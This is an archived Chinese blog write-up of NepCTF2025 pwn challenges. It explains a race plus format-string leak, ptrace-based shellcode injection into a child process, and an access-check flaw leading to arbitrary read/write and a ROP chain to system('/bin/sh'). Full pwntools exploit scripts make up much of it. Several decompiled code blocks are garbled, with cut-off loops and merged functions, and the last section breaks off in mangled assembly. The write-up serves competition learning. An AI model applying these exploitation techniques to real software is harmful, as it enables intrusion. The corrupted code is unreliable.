---
title: nep2025
author: zer00ne
blog_name: Hexo
blog_url: https://khighl.github.io/
source_url: https://khighl.github.io/2025/07/29/nep2025
published_at: '2025-07-28'
archived_at: '2027-01-01'
category: 03-binary-reverse
tags: []
summary: NEPCTF2025-pwn| 0 | 前言今年的nep和往年比简单不少,但对我来说还是很有挑战的 QwQ 之前的半个月因为学iot和kernel导致我对二进制安全有点提不起兴趣,但是nep一下把我的状态打满了 :) 本次的成绩为4/5,差一点ak了
  | 1 | 题目解析0x00.Time 12345678910111...
license: 版权归原作者所有
content_hash: sha256:6aaf0d204799ad64090ba161c8be5d9a318732b62274560c62c2f3c191dbab0d
---

> **原文标题**：nep2025
> **作者 / 博客**：zer00ne（[Hexo](https://khighl.github.io/)）
> **原文链接**：<https://khighl.github.io/2025/07/29/nep2025>
> **发布日期**：2025-07-28 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# NEPCTF2025-pwn

## | 0 | 前言

今年的nep和往年比简单不少,但对我来说还是很有挑战的 QwQ

之前的半个月因为学iot和kernel导致我对二进制安全有点提不起兴趣,但是nep一下把我的状态打满了 :)

本次的成绩为4/5,差一点ak了

## | 1 | 题目解析

### 0x00.Time

![1753760462796](./images/01.webp)

```c
unsigned __int64 input_my_name()
{
  char *argv[5]; // [rsp+10h] [rbp-30h] BYREF
  unsigned __int64 v2; // [rsp+38h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  puts("please input your name:");
  __isoc99_scanf("%100s", name);
  puts("I will tell you all file names in the current directory!");
  argv[0] = "/bin/ls";
  argv[1] = "/";
  argv[2] = "-al";
  argv[3] = 0LL;
  if ( !fork() )
    execve("/bin/ls", argv, 0LL);
  wait(0LL);
  puts("good luck :-)");
  return v2 - __readfsqword(0x28u);
}
```

```c
__int64 input_filename()
{
  puts("input file name you want to read:");
  __isoc99_scanf("%s", file);
  if ( !strstr(file, "flag") )
    return 1LL;
  puts("flag is not allowed!");
  return 0LL;
}
```

向全局变量出入一个100字节的name,然后列出根目录下的文件

检查输入的文件名,如果是flag就要重新输入(注意此时flag被输入了filename)

然后开启一个子线程运行work函数

```c
unsigned __int64 __fastcall work(void *a1)
{
  unsigned int v1; // eax
  int i; // [rsp+4h] [rbp-46Ch]
  int j; // [rsp+8h] [rbp-468h]
  int fd; // [rsp+Ch] [rbp-464h]
  char v6[96]; // [rsp+10h] [rbp-460h] BYREF
  char v7[16]; // [rsp+70h] [rbp-400h] BYREF
  char buf[1000]; // [rsp+80h] [rbp-3F0h] BYREF
  unsigned __int64 v9; // [rsp+468h] [rbp-8h]

  v9 = __readfsqword(0x28u);
  md5_1_(v6);
  v1 = strlen(file);
  md5_2_(v6, file, v1);
  md5_3_(v6, v7);
  puts("I will tell you last file name content in md5:");
  for ( i = 0; i = 0 )
  {
    read(fd, buf, 0x3E8uLL);
    close(fd);
    printf("hello ");
    printf(name);
    puts(" ,your file read done!");
  }
  else
  {
    puts("file not found!");
  }
  return v9 - __readfsqword(0x28u);
}
```

先计算filename的md5,然后如果文件存在,就把文件读入内存,并打印name

很明显这里存在着非栈上格式化字符串漏洞,通过%p/%x可以将读入内存的文件内容dump出来

现在我们需要的是打开flag文件,可是input_filename有过滤

#### 线程相关

- 线程与进程关系

进程（Process） 是资源的集合（有自己独立的内存空间、文件描述符、栈等）

- 线程（Thread） 是进程中的一个执行流（共享内存、文件描述符，但有自己栈、寄存器等）。

线程是”轻量级”的进程，多个线程共享一个进程的大部分资源。

- 线程竞争

线程竞争（race condition）是指多个线程同时访问共享资源，并试图对其进行读写操作时，由于访问时序不确定，导致程序执行结果不一致或错误的现象

通常产生于

多线程环境中共享资源未加锁（或锁不当）

- 写操作与写操作、写操作与读操作同时发生
- 时序不可控，调度由内核或调度器决定

本题中,work线程和main进程同时访问了filename,分别为读入与打开

同时由于work进行了一次md5计算,打开时刻会靠后

![1753778681442](./images/02.webp)

我们只需要在输入一个一个文件名后立马输入第二个文件名flag就有可能实现在open前替换filename为flag

然后通过格式化字符串将flag打印

#### EXP

```python
from pwn import *
#io=process('./pwn')
context.log_level='debug'
io=remote("nepctf32-1ris-vabv-sri2-p9kvlhq2i224.nepctf.com",443,ssl=True,sni="nepctf32-1ris-vabv-sri2-p9kvlhq2i224.nepctf.com")
def bug():
    gdb.attach(io)
name=f"%{12+9}$p".encode()
for  i in range(0x10):
    name+=f"-%{13+9+i}$p".encode()
io.sendlineafter(b"please input your name:\n",name)
file=b"time"
io.sendlineafter(b"input file name you want to read:\n",file)
io.sendlineafter(b"input file name you want to read:\n",b"flag")

io.interactive()
```

解码flag

```python
def hex_to_string(hex_list):
    result = b""
    for val in hex_list:
        num = int(val, 16)
        # 计算需要多少字节表示这个数
        byte_len = (num.bit_length() + 7) // 8
        # 转换为字节串（小端）
        b = num.to_bytes(byte_len, byteorder='little')
        result += b
    return result.decode(errors='replace')  # errors='replace' 防止乱码崩溃

hex_data = [
    "0x2bc422698ba00f71",
    "0x627b46544370654e",
    "0x2d31376661383262",
    "0x3162372d66323762",
    "0x382d363633612d64",
    "0x3632326534363763",
    "0xa7d353564"
]

print(hex_to_string(hex_data))

#q��i"�+NepCTF{bb28af71-b72f-7b1d-a366-8c764e226d55}
```

### 0x01smallbox

程序逻辑很简单

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  __pid_t pid; // [rsp+4h] [rbp-Ch]

  setbuf(stdin, 0LL);
  setbuf(stdout, 0LL);
  setbuf(stderr, 0LL);
  if ( mmap((void *)0xDEADC0DE000LL, 0x1000uLL, 7, 50, -1, 0LL) == (void *)0xDEADC0DE000LL )
  {
    puts("[+] please input your shellcode: ");
    pid = fork();
    if ( pid
long ptrace(enum __ptrace_request request, pid_t pid, void *addr, void *data);
```

参数
含义

`request`
请求类型

`pid`
被调试进程的 PID

`addr`
地址参数（依赖于请求类型）

`data`
数据参数（依赖于请求类型）

常见的请求宏

宏名
描述

`PTRACE_TRACEME`
表示自己要被父进程调试（子进程调用）

`PTRACE_PEEKDATA`/`PTRACE_PEEKUSER`
读取数据或用户区（寄存器）

`PTRACE_POKEDATA`/`PTRACE_POKEUSER`
写入数据或用户区（寄存器）

`PTRACE_GETREGS`/`PTRACE_SETREGS`
获取或设置所有通用寄存器（x86、x86_64）

`PTRACE_CONT`
继续执行被暂停的子进程

`PTRACE_SINGLESTEP`
单步执行

`PTRACE_ATTACH`
附加到一个正在运行的进程（类似 GDB attach）

`PTRACE_DETACH`
从目标进程分离，目标继续运行

`PTRACE_SYSCALL`
每次系统调用前暂停目标，常用于 syscall hook

`PTRACE_KILL`
杀死被调试进程

`PTRACE_SEIZE`
非侵入式 attach，用于新型调试接口

`PTRACE_INTERRUPT`
中断目标（常用于 SEIZE 模式）

我们使用的gdb就是依赖于ptrace调用,我们在gdb中可以对被调试的进程进行内存写入,内存查看,寄存器修改等等操作,几乎可以控制子进程的所有行为

回到题目,我们看到子进程在fork后立马进入了while(1),并没有开启沙箱,所以思路很简单:父进程附加到子进程上,将shellcode注入子进程,后修改子进程的RIP修改为0xDEADC0DE000,最后脱离子进程,子进程便开始执行父进程注入的shellcode

#### EXP

```python
from pwn import *
#io=process('./pwn')
io=remote("nepctf32-infg-wkc9-bblj-arh6h95nc659.nepctf.com",443,ssl=True,sni="nepctf32-infg-wkc9-bblj-arh6h95nc659.nepctf.com")
context.arch='amd64'
context.log_level='debug'
def bug():
    gdb.attach(io,"b read")
io.recvuntil(b"[+] please input your shellcode: ")
shellcode =asm("mov r14d, DWORD PTR [rbp-0xc]")
print("已获得子进程pid")
"""orw
0xdeadc0de000:	0x010101010101b848	0x672e2fb848500101
0xdeadc0de010:	0x043148010166606d	0xf631d231e7894824
0xdeadc0de020:	0x01ba41050f58026a	0x0301f28141010102
0xdeadc0de030:	0x6ad2315f016a0101	0x00050f58286a5e03
"""
shellcode+=asm(shellcraft.ptrace(16,"r14"))
shellcode+=asm('''
    mov rcx,0x500000000
loop:
    sub rcx,1
    test rcx,rcx
    jnz loop
        ''')
print("进程附加成功")
shellcode+=asm(shellcraft.ptrace(12,"r14",0,0xDEADC0DE000+0x500))
shellcode+=asm("mov rsp,0xDEADC0DE588;mov rax, 0xDEADC0DE000;push rax;mov rsp,0xDEADC0DE800")
shellcode+=asm(shellcraft.ptrace(5, "r14", 0xDEADC0DE000,0x010101010101b848))
shellcode+=asm(shellcraft.ptrace(5, "r14", 0xDEADC0DE000+8,0x672e2fb848500101))
shellcode+=asm(shellcraft.ptrace(5, "r14", 0xDEADC0DE000+0x10,0x043148010166606d))
shellcode+=asm(shellcraft.ptrace(5, "r14", 0xDEADC0DE000+0x18,0xf631d231e7894824))
shellcode+=asm(shellcraft.ptrace(5, "r14", 0xDEADC0DE000+0x20,0x01ba41050f58026a))
shellcode+=asm(shellcraft.ptrace(5, "r14", 0xDEADC0DE000+0x28,0x0301f28141010102))
shellcode+=asm(shellcraft.ptrace(5, "r14", 0xDEADC0DE000+0x30,0x6ad2315f016a0101))
shellcode+=asm(shellcraft.ptrace(5, "r14", 0xDEADC0DE000+0x38,0x00050f58286a5e03))
#================================================================================================================
shellcode+=asm(shellcraft.ptrace(13,"r14",0,0xDEADC0DE000+0x500))
#================================================================================================================
shellcode+=asm(shellcraft.ptrace(17,"r14", 0, 0))
shellcode+=asm("jmp $")
io.send(shellcode)
io.interactive()
```

我们可以从栈上获得子进程的进程号,然后attach上去,注意attach需要相对比较长的时间

通常情况下可以使用wait调用等到附加成功,但本题只能调用ptrace,我们可以写一个loop强行等待到attach成功

然后就是常规的将shellcode写入子进程,最后PTRACE_DETACH脱离子进程

### 0x03ASTRAY

自定义的菜单题,实现了一个可以以usr和master身份管理一个记事本的系统

```c
int __fastcall __noreturn main(int argc, const char **argv, const char **envp)
{
  int v3; // [rsp+Ch] [rbp-14h] BYREF
  __int64 v4; // [rsp+10h] [rbp-10h]
  unsigned __int64 v5; // [rsp+18h] [rbp-8h]

  v5 = __readfsqword(0x28u);
  initstream(argc, argv, envp);
  v3 = 0;
  v4 = init();
  while ( 1 )
  {
    puts("Which permission do you want to log in with?(1:manager 1000:user)");
    __isoc99_scanf("%d", &v3);
    puts("What action do you want to take?");
    if ( v3 == 1 )
    {
      manager_operation(v4);
    }
    else if ( v3 == 1000 )
    {
      user_operation();
    }
  }
}
```

其中init中实现了对内容堆块的申请,初始化,并为每个堆块标记了权限

其中operate_chunk的结构为

```c
00000000 usr_chunk       struc ; (sizeof=0x18, mappedto_8)
00000000 chunk           dq ?  //堆地址
00000008 right           dq ?  //权限
00000010 operat_code     dq ?  //操作码
```

```c
__int64 init()
{
  int i; // [rsp+Ch] [rbp-14h]
  void *v2; // [rsp+10h] [rbp-10h]
  __int64 v3; // [rsp+18h] [rbp-8h]

  v2 = malloc(0x2000uLL);
  chunk_list[0] = (__int64)v2;
  right_list[0] = 0x10;
  for ( i = 1; i  9 )
      right_list[4 * i] = 3;                    // usr
    else
      right_list[4 * i] = 2;                    // manage
  }
  onlyuser = 1000;
  operat_chunk = (usr_chunk *)malloc(0x18uLL);
  LODWORD(operat_chunk->operat_code) = 0;
  operat_chunk->chunk = 0LL;
  LODWORD(operat_chunk->right) = 0;
  v3 = chunk_list[0];
  *(_DWORD *)chunk_list[0] = 1;
  *(_QWORD *)(v3 + 0x10) = &onlyuser;
  *(_QWORD *)(v3 + 8) = malloc(0x18uLL);
  *(_DWORD *)(*(_QWORD *)(v3 + 8) + 16LL) = 0;
  **(_QWORD **)(v3 + 8) = 0LL;
  *(_DWORD *)(*(_QWORD *)(v3 + 8) + 8LL) = 0;
  return v3;
}
```

chunk[0]被标记为0x10,chunk[1~9]为3,其余为2

```c
ssize_t user_operation()
{
  ssize_t result; // rax
  signed int v1; // [rsp+Ch] [rbp-24h] BYREF
  char s[24]; // [rsp+10h] [rbp-20h] BYREF
  unsigned __int64 v3; // [rsp+28h] [rbp-8h]

  v3 = __readfsqword(0x28u);
  v1 = 0;
  memset(s, 0, 0x10uLL);
  puts("user read from logs(USER_read)");
  puts("user write to logs(USER_write)");
  read(0, s, 0xFuLL);
  puts("Which storage area do you want to operate on?");
  puts("10-19: user can visit");
  __isoc99_scanf("%d", &v1);
  if ( (unsigned int)check(v1, s, 1000) )
  {
    operat_chunk->chunk = chunk_list[2 * v1];
    LODWORD(operat_chunk->right) = right_list[4 * v1];
    permission_confirm((__int64)operat_chunk, s);
    if ( LODWORD(operat_chunk->operat_code) == 1 )
    {
      return read(0, (void *)operat_chunk->chunk, 0xFFuLL);// "USER_write"
    }
    else
    {
      result = LODWORD(operat_chunk->operat_code);
      if ( (_DWORD)result == 4 )
        return write(1, (const void *)operat_chunk->chunk, 0xFFuLL);// "USER_read"
    }
  }
  else
  {
    puts("permission denied");
    return 0xFFFFFFFFLL;
  }
  return result;
}
```

在usr操作中,可以进行的子操作有usr_write和usr_read

其中检查函数

```c
__int64 __fastcall check(unsigned int Id, const char *s, int a3)
{
  __int64 *v5; // [rsp+18h] [rbp-8h]

  if ( Id >= 20 )
    return 0LL;
  if ( strcmp(s, "MANAGER_visit")
    && strcmp(s, "MANAGER_read")
    && strcmp(s, "MANAGER_write")
    && strcmp(s, "USER_read")
    && strcmp(s, "USER_write") )
  {
    return 0LL;
  }
  v5 = &chunk_list[2 * (int)Id];
  if ( a3 == 1000 )
  {
    if ( !strcmp(s, "USER_write") && (v5[1] & 1) == 0 )
      return 0LL;
  }
  else if ( !strcmp(s, "MANAGER_write") )
  {
    if ( (v5[1] & 2) == 0 )
      return 0LL;
  }
  else if ( !strcmp(s, "MANAGER_visit") && !operat_chunk->chunk )
  {
    return 0LL;
  }
  return 1LL;
}
```

对usr_read无检查,usr_write会通过&操作检查权限是否符合3&1=1/2&1=0

所以usr_read只能写chunk[1~9]

然后根据操作字符串,映射对应的操作码

```c
int __fastcall permission_confirm(__int64 a1, const char *a2)
{
  int result; // eax

  if ( !strcmp(a2, "MANAGER_visit") )
  {
    result = a1;
    *(_DWORD *)(a1 + 0x10) = 8;
  }
  else if ( !strcmp(a2, "MANAGER_read") )
  {
    result = a1;
    *(_DWORD *)(a1 + 0x10) = 4;
  }
  else if ( !strcmp(a2, "MANAGER_write") )
  {
    result = a1;
    *(_DWORD *)(a1 + 0x10) = 2;
  }
  else if ( !strcmp(a2, "USER_read") )
  {
    result = a1;
    *(_DWORD *)(a1 + 0x10) = 4;
  }
  else
  {
    result = strcmp(a2, "USER_write");
    if ( !result )
    {
      result = a1;
      *(_DWORD *)(a1 + 0x10) = 1;
    }
  }
  return result;
}
```

将造作字符串转化为对应的操作码

```c
ssize_t __fastcall manager_operation(__int64 a1)
{
  ssize_t result; // rax
  int v2; // [rsp+18h] [rbp-28h] BYREF
  signed int Id; // [rsp+1Ch] [rbp-24h] BYREF
  char s[24]; // [rsp+20h] [rbp-20h] BYREF
  unsigned __int64 v5; // [rsp+38h] [rbp-8h]

  v5 = __readfsqword(0x28u);
  v2 = 0;
  Id = 0;
  memset(s, 0, 0x10uLL);
  puts("manager read from logs(MANAGER_read)");
  puts("manager write to logs(MANAGER_write)");
  puts("visit user(MANAGER_visit)");
  read(0, s, 0xFuLL);                           // "MANAGER_visit"
                                                // "MANAGER_read"
                                                // "MANAGER_write"
  puts("Which storage area do you want to operate on?");
  puts("1-19: manager can visit");
  __isoc99_scanf("%d", &Id);
  if ( !(unsigned int)check(Id, s, 1) )
  {
    puts("permission denied");
    return 0xFFFFFFFFLL;
  }
  **(_QWORD **)(a1 + 8) = chunk_list[2 * Id];
  *(_DWORD *)(*(_QWORD *)(a1 + 8) + 8LL) = right_list[4 * Id];
  permission_confirm(*(_QWORD *)(a1 + 8), s);
  if ( *(_DWORD *)(*(_QWORD *)(a1 + 8) + 0x10LL) == 8 )// "MANAGER_visit"
  {
    puts("1: manager visit user to read from user_logs");
    puts("2: manager visit user to write to user_logs");
    __isoc99_scanf("%d", &v2);
    if ( !checkvisit(v2) )
    {
      puts("permission denied visit");
      return 0xFFFFFFFFLL;
    }
    if ( v2 == 1 )
    {
      *(_DWORD *)(*(_QWORD *)(a1 + 8) + 0x10LL) = 6;
    }
    else if ( v2 == 2 )
    {
      *(_DWORD *)(*(_QWORD *)(a1 + 8) + 0x10LL) = 3;
    }
  }
  switch ( *(_DWORD *)(*(_QWORD *)(a1 + 8) + 0x10LL) )
  {
    case 6:
      return write(1, **(const void ***)(*(_QWORD *)(a1 + 0x10) + 8LL), 0xFFuLL);// "1: manager visit user to read from user_logs"
    case 3:
      return read(0, **(void ***)(*(_QWORD *)(a1 + 0x10) + 8LL), 0xFFuLL);// "2: manager visit user to write to user_logs"
    case 4:
      return write(1, **(const void ***)(a1 + 8), 0xFFuLL);// "MANAGER_read"
  }
  result = *(unsigned int *)(*(_QWORD *)(a1 + 8) + 0x10LL);
  if ( (_DWORD)result == 2 )                    // "MANAGER_write"
    return read(0, **(void ***)(a1 + 8), 0xFFuLL);
  return result;
}
```

manager_operation中提供了两类操作,分别是manager_write/read与manager_write_usr/manager_read_usr

check复用了usr中的check,仍然是对read操作无检查

对manager_write进行了堆块权限的检查

对manager_operate_usr是根据进行的最后一次usr操作的chunk确定,还会���外调用checkvisit进行检查

```c
_BOOL8 __fastcall checkvisit(int a1)
{
  if ( a1 == 1 )
    return 1LL;
  return a1 != 2 || (operat_chunk->operat_code & 4) == 0;
}
```

要求进行操作的堆块进行的最后一次usr操作的操作码不能是4(正常来说,必须是能在usr态编辑的chunk才能保证操作码不为4)

由于这个系统对read的检查不够严格,我们可以随便read,其中最特殊的chunk便是chunk[0],拥有最特殊的权限0x10,

![1753783341001](./images/03.webp)

chunk[0]中也包含着堆地址与PIE偏移

我们先把exp.py的自定义函数写好

```python
from pwn import *
io=process('./pwn')
#io=remote("nepctf32-nhc3-ipgm-a41k-fqjcvtlc0394.nepctf.com",443,ssl=True,sni="nepctf32-nhc3-ipgm-a41k-fqjcvtlc0394.nepctf.com")
libc=ELF('libc.so.6')
def bug():
    gdb.attach(io)
def ch(Id):
    io.sendlineafter(b"(1:manager 1000:user)\n",str(Id).encode())
def usr_write(Id,payload):
    ch(1000)
    io.sendafter(b"user write to logs(USER_write)\n",b"USER_write")
    io.sendlineafter(b"10-19: user can visit\n",str(Id).encode())
    io.send(payload)
def usr_read(Id):
    ch(1000)
    io.sendafter(b"user write to logs(USER_write)\n",b"USER_read")
    io.sendlineafter(b"10-19: user can visit\n",str(Id).encode())
def man_write(Id,payload):
    ch(1)
    io.sendafter(b"visit user(MANAGER_visit)\n",b"MANAGER_write")
    io.sendlineafter(b"1-19: manager can visit",str(Id).encode())
    io.send(payload)
def man_read(Id):
    ch(1)
    io.sendafter(b"visit user(MANAGER_visit)\n",b"MANAGER_read")
    io.sendlineafter(b"1-19: manager can visit",str(Id).encode())
def man_write_usr(Id,payload):
    ch(1)
    io.sendafter(b"visit user(MANAGER_visit)\n",b"MANAGER_visit")
    io.sendlineafter(b"1-19: manager can visit",str(Id).encode())
    io.sendlineafter(b"2: manager visit user to write to user_logs",b"2")
    io.send(payload)
def man_read_usr(Id):
    ch(1)
    io.sendafter(b"visit user(MANAGER_visit)\n",b"MANAGER_visit")
    io.sendlineafter(b"1-19: manager can visit",str(Id).encode())
    io.sendlineafter(b"2: manager visit user to write to user_logs",b"1")
```

先是manager_read(0),获得两个地址

```python
man_read(0)
io.recvuntil(b"\x01\x00\x00\x00\x00\x00\x00\x00")
heap=u64(io.recv(8))-0x22d0
pie=u64(io.recv(8))-0x41a0
print(f"heap=>{hex(heap)}")
print(f"pie=>{hex(pie)}")
```

![1753783522045](./images/04.webp)

在manager_write_usr中,操作的堆地址便是从*((void* )(chunk[0])+1)中获得

如果我们可以控制chunk[0],便可以对任意地址进行单次0xff大小的写入

但是想要操作chunk[0],使用usr_write或manager_write是不行的,因为会有严格的权限检查

使用manager_write_usr,虽然不会进行权限检查,但是要求被操作的堆块在usr态被标记了非read操作

但是我们又无法使用usr_write为chunk[0]打上write操作码1

check检查最大的问题就是,完全没有考虑以usr态输入manager相关操作字符串会怎么样?

首先是可以通过check检查,因为如果以usr态进入且操作字符串不为usr_write就会返回1

在permission_confirm中,并不会检查身份,即使以usr身份进行manager操作,也会返回合法的操作码

也就是如果我们以usr身份对chunk[0]进行manager操作,不光不会报错,还可以为chunk[0]添加一个非4的操作码,这样我们就可以用manager_write_usr操作chunk[0]了

```python
def get_right():
    ch(1000)
    io.sendafter(b"user write to logs(USER_write)\n",b"MANAGER_visit")
    io.sendlineafter(b"10-19: user can visit\n",str(0).encode())
```

```python
usr_write(10,b'a'*0x50)
get_right()
head=heap+0x2a0#即chank[0]的地址
```

然后我们可以对任意地址进行写,但是我们只有一次机会,因为把chunk[0]修改后便无法再次直接使用manager_write_usr操作chunk[0]

我们无法使用manager_write操作chunk[0]是因为chunk[0]的权限太特殊了,是0x10

如果我们把chunk[0]的权限修改为0xf,那么manager_write便可以直接操作chunk[0]:配合manager_write_usr可以实现任意地址写;配合manager_read可以实现任意地址读

```python
man_write_usr(0,p64(0)+p64(heap+0x22d0)+p64(head+0x18)+p64(head+0x20)+p64(head+0x28)+p64(pie+0x4068))
man_write_usr(0,p64(0xf))#修改权限
```

对got表进行读,获得libc_base,从而获得environ地址

```python
man_write(0,p64(0)+p64(heap+0x22d0)+p64(head+0x18)+p64(head+0x20)+p64(head+0x28)+p64(pie+0x4020))
man_read_usr(0)
io.recvline()
#===
base=u64(io.recv(8))-0x21b780
print(f"base=>{hex(base)}")
```

对environ进行读,获得stack地址

```python
stack=base+libc.sym.environ
man_write(0,p64(0)+p64(heap+0x22d0)+p64(head+0x18)+p64(head+0x20)+p64(head+0x28)+p64(stack))
man_read_usr(0)
io.recvline()
stack=u64(io.recv(8))
print(f"stack=>{hex(stack)}")
```

对manager_operat的返回地址进行写,通过ROP进行getshell

```python
man_write(0,p64(0)+p64(heap+0x22d0)+p64(head+0x18)+p64(head+0x20)+p64(head+0x28)+p64(stack-0x150))
#-0x150
rdi=base+0x000000000002a3e5
system=base+0x50d70
bin_sh=base+0x00000000001d8678

payload=p64(rdi+1)+p64(rdi)+p64(bin_sh)+p64(system)
man_write_usr(0,payload)

io.interactive()
```

实际操作中,不知道为什么远程的got表中地址和本地不一致,无法计算libc,转而使用IO指针,才得到libc_base

#### EXP

```python
from pwn import *
io=process('./pwn')
#io=remote("nepctf32-nhc3-ipgm-a41k-fqjcvtlc0394.nepctf.com",443,ssl=True,sni="nepctf32-nhc3-ipgm-a41k-fqjcvtlc0394.nepctf.com")
libc=ELF('libc.so.6')
def bug():
    gdb.attach(io)
def ch(Id):
    io.sendlineafter(b"(1:manager 1000:user)\n",str(Id).encode())
def usr_write(Id,payload):
    ch(1000)
    io.sendafter(b"user write to logs(USER_write)\n",b"USER_write")
    io.sendlineafter(b"10-19: user can visit\n",str(Id).encode())
    io.send(payload)
def usr_read(Id):
    ch(1000)
    io.sendafter(b"user write to logs(USER_write)\n",b"USER_read")
    io.sendlineafter(b"10-19: user can visit\n",str(Id).encode())
def man_write(Id,payload):
    ch(1)
    io.sendafter(b"visit user(MANAGER_visit)\n",b"MANAGER_write")
    io.sendlineafter(b"1-19: manager can visit",str(Id).encode())
    io.send(payload)
def man_read(Id):
    ch(1)
    io.sendafter(b"visit user(MANAGER_visit)\n",b"MANAGER_read")
    io.sendlineafter(b"1-19: manager can visit",str(Id).encode())
def man_write_usr(Id,payload):
    ch(1)
    io.sendafter(b"visit user(MANAGER_visit)\n",b"MANAGER_visit")
    io.sendlineafter(b"1-19: manager can visit",str(Id).encode())
    io.sendlineafter(b"2: manager visit user to write to user_logs",b"2")
    io.send(payload)
def man_read_usr(Id):
    ch(1)
    io.sendafter(b"visit user(MANAGER_visit)\n",b"MANAGER_visit")
    io.sendlineafter(b"1-19: manager can visit",str(Id).encode())
    io.sendlineafter(b"2: manager visit user to write to user_logs",b"1")
def get_right():
    ch(1000)
    io.sendafter(b"user write to logs(USER_write)\n",b"MANAGER_visit")
    io.sendlineafter(b"10-19: user can visit\n",str(0).encode())
man_read(0)
bug()
io.recvuntil(b"\x01\x00\x00\x00\x00\x00\x00\x00")
heap=u64(io.recv(8))-0x22d0
pie=u64(io.recv(8))-0x41a0
print(f"heap=>{hex(heap)}")
print(f"pie=>{hex(pie)}")
usr_write(10,b'a'*0x50)
get_right()

head=heap+0x2a0
man_write_usr(0,p64(0)+p64(heap+0x22d0)+p64(head+0x18)+p64(head+0x20)+p64(head+0x28)+p64(pie+0x4068))
man_write_usr(0,p64(0xf))
man_write(0,p64(0)+p64(heap+0x22d0)+p64(head+0x18)+p64(head+0x20)+p64(head+0x28)+p64(pie+0x4020))
man_read_usr(0)
io.recvline()
#===
base=u64(io.recv(8))-0x21b780
print(f"base=>{hex(base)}")
stack=base+libc.sym.environ
man_write(0,p64(0)+p64(heap+0x22d0)+p64(head+0x18)+p64(head+0x20)+p64(head+0x28)+p64(stack))
man_read_usr(0)
io.recvline()
stack=u64(io.recv(8))
print(f"stack=>{hex(stack)}")
man_write(0,p64(0)+p64(heap+0x22d0)+p64(head+0x18)+p64(head+0x20)+p64(head+0x28)+p64(stack-0x150))
#-0x150
rdi=base+0x000000000002a3e5
system=base+0x50d70
bin_sh=base+0x00000000001d8678

payload=p64(rdi+1)+p64(rdi)+p64(bin_sh)+p64(system)
man_write_usr(0,payload)

io.interactive()

#NepCTF{8e23f408-a803-a4fd-6766-cda58af313ee}
```

### 0x04canutrytry

依旧菜单题

```c
void __fastcall __noreturn main(void *a1, char **a2, char **a3)
{
  int v3; // [rsp+4h] [rbp-2Ch] BYREF
  unsigned __int64 v4; // [rsp+18h] [rbp-18h]

  v4 = __readfsqword(0x28u);
  init();
  while ( 1 )
  {
    while ( 1 )
    {
      menu(a1, a2);
      a2 = (char **)&v3;
      a1 = &std::cin;
      std::istream::operator>>(&std::cin, &v3);
      if ( v3 != 1 )
        break;
      visit();
    }
    if ( v3 != 2 )
      exit(0);
    leave();
  }
}
```

init中把flag读入bss中,并开启沙箱,白名单留下open,read,write

```c
void init()
{
  setbuf(stdout, 0LL);
  setbuf(stdin, 0LL);
  setbuf(stderr, 0LL);
  stream = fopen("flag", "r");
  if ( stream )
  {
    if ( fgets(byte_4053C0, 64, stream) )
    {
      qword_4053B0 = seccomp_init(0LL);
      if ( qword_4053B0 )
      {
        seccomp_rule_add(qword_4053B0, 2147418112LL, 0LL, 0LL);
        seccomp_rule_add(qword_4053B0, 2147418112LL, 1LL, 0LL);
        seccomp_rule_add(qword_4053B0, 2147418112LL, 3LL, 0LL);
        seccomp_rule_add(qword_4053B0, 2147418112LL, 202LL, 0LL);
        seccomp_load(qword_4053B0);
      }
      else
      {
        perror("seccomp_init");
      }
    }
    else
    {
      perror("Error reading flag");
    }
  }
  else
  {
    perror("Error opening flag");
  }
}
```

IDA的反编译没有把异常处理部分展示出

menu处的异常处理为

```c
.text:0000000000401F19 ;   catch(char const*) // owned by 401ED4
.text:0000000000401F19                 endbr64
.text:0000000000401F1D                 cmp     rdx, 1
.text:0000000000401F21                 jz      short loc_401F2B
.text:0000000000401F23                 mov     rdi, rax        ; struct _Unwind_Exception *
.text:0000000000401F26                 call    __Unwind_Resume
.text:0000000000401F2B ; ---------------------------------------------------------------------------
.text:0000000000401F2B
.text:0000000000401F2B loc_401F2B:                             ; CODE XREF: main+6Ej
.text:0000000000401F2B                 mov     rdi, rax        ; void *
.text:0000000000401F2E                 call    ___cxa_begin_catch
.text:0000000000401F33                 mov     [rbp+var_20], rax
.text:0000000000401F37 ;   try {
.text:0000000000401F37                 call    sub_4016EC
```

visit与leave的异常处理部分

```c
.text:0000000000401F7B ;   catch(char const*) // owned by 401EEA
.text:0000000000401F7B                 endbr64
.text:0000000000401F7F                 cmp     rdx, 1
.text:0000000000401F83                 jz      short loc_401F8D
.text:0000000000401F85                 mov     rdi, rax        ; struct _Unwind_Exception *
.text:0000000000401F88                 call    __Unwind_Resume
.text:0000000000401F8D ; ---------------------------------------------------------------------------
.text:0000000000401F8D
.text:0000000000401F8D loc_401F8D:                             ; CODE XREF: main+D0j
.text:0000000000401F8D                 mov     rdi, rax        ; void *
.text:0000000000401F90                 call    ___cxa_begin_catch
.text:0000000000401F95                 mov     [rbp+var_28], rax
.text:0000000000401F99                 lea     rax, aYouCatchTheErr ; "you catch the error "
.text:0000000000401FA0                 mov     rsi, rax
.text:0000000000401FA3                 lea     rax, _ZSt4cout  ; std::cout
.text:0000000000401FAA                 mov     rdi, rax
.text:0000000000401FAD ;   try {
.text:0000000000401FAD                 call    __ZStlsISt11char_traitsIcEERSt13basic_ostreamIcT_ES5_PKc ; std::operator>(std::ostream &,char const*)
.text:0000000000401FB2                 mov     rdx, rax
.text:0000000000401FB5                 mov     rax, [rbp+var_28]
.text:0000000000401FB9                 mov     rsi, rax
.text:0000000000401FBC                 mov     rdi, rdx
.text:0000000000401FBF                 call    __ZStlsISt11char_traitsIcEERSt13basic_ostreamIcT_ES5_PKc ; std::operator>(std::ostream &,char const*)
.text:0000000000401FC4                 mov     rdx, cs:_ZSt4endlIcSt11char_traitsIcEERSt13basic_ostreamIT_T0_ES6__ptr
.text:0000000000401FCB                 mov     rsi, rdx
.text:0000000000401FCE                 mov     rdi, rax
.text:0000000000401FD1                 call    __ZNSolsEPFRSoS_E ; std::ostream::operator>(std::ostream &,char const*)
.text:0000000000401FEF                 mov     rdx, cs:_ZSt4endlIcSt11char_traitsIcEERSt13basic_ostreamIT_T0_ES6__ptr
.text:0000000000401FF6                 mov     rsi, rdx
.text:0000000000401FF9                 mov     rdi, rax
.text:0000000000401FFC                 call    __ZNSolsEPFRSoS_E ; std::ostream::operator>(&std::cout, "going to nep...");
  std::ostream::operator>);
